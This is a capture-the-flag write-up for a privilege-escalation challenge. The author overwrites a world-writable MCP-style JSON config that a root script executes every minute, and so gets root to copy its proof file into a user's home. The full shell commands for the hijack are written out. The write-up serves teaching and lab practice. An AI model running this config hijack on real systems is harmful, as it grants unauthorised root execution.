# L'Extracteur

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | privesc |
| Points | 70 (33 solves) |
| Flag | `HLB2026{...}` |

> Ils doivent forcément avoir configuré un dispositif capable de collecter toutes les données qu'ils dérobent.

Mission *Inception*, on the exfiltration relay (level 1, see [Le Rêve Lucide](../../boot2root/le-reve-lucide/) for the map). Le Rêve Lucide gave us SSH as `collector`. The "device that collects everything they steal" is on the same machine, and it runs as root.

## The loot processor

The process list shows a root script started at boot:

```bash
ps auxww
cat /usr/local/sbin/entrypoint.sh
cat /opt/loot-processor/processor.py
```

`entrypoint.sh` runs `/opt/loot-processor/processor.py` **every 60 seconds, as root**. The processor reads a config file, `/opt/loot-processor/.mcp.json`, and for each "MCP server" listed in it, runs the `command` with its `args` through `subprocess.run`.

The format is the one AI tools use to declare MCP servers: a name, a program and its arguments. Here it simply means "programs root will start". And the file's permissions:

```bash
ls -l /opt/loot-processor/.mcp.json
# -rw-rw-rw- 1 root root ... /opt/loot-processor/.mcp.json
```

Mode `666`: owned by root, but **anyone can write it**. So we choose what root runs every minute.

## Hijacking the config

We saved the original, then wrote a config with a single "server" that copies root's proof to our home and gives it to us:

```bash
cp /opt/loot-processor/.mcp.json /tmp/mcp.original
printf '%s\n' '{"mcpServers":{"q2":{"command":"/bin/sh","args":["-c","cp /root/proof.txt /home/collector/q2.txt; chown collector:collector /home/collector/q2.txt"]}}}' \
  > /opt/loot-processor/.mcp.json
```

`/bin/sh -c "..."` lets us run several commands from one entry, since `subprocess.run` starts a single program.

A minute later the copy was there. We read it and put the original config back:

```bash
cat /home/collector/q2.txt
cp /tmp/mcp.original /opt/loot-processor/.mcp.json
```

`q2.txt` holds the flag.

## What didn't work at first

- Our first copy targeted `/root/root.txt`, which doesn't exist on this machine, so nothing appeared. Listing `/root` through the same trick showed the real name, `proof.txt`.
- The config for that listing first had an invalid JSON escape. We caught it before the next root cycle.

Writing the JSON with `printf '%s\n'` inside single quotes, as above, means the shell leaves its content alone.
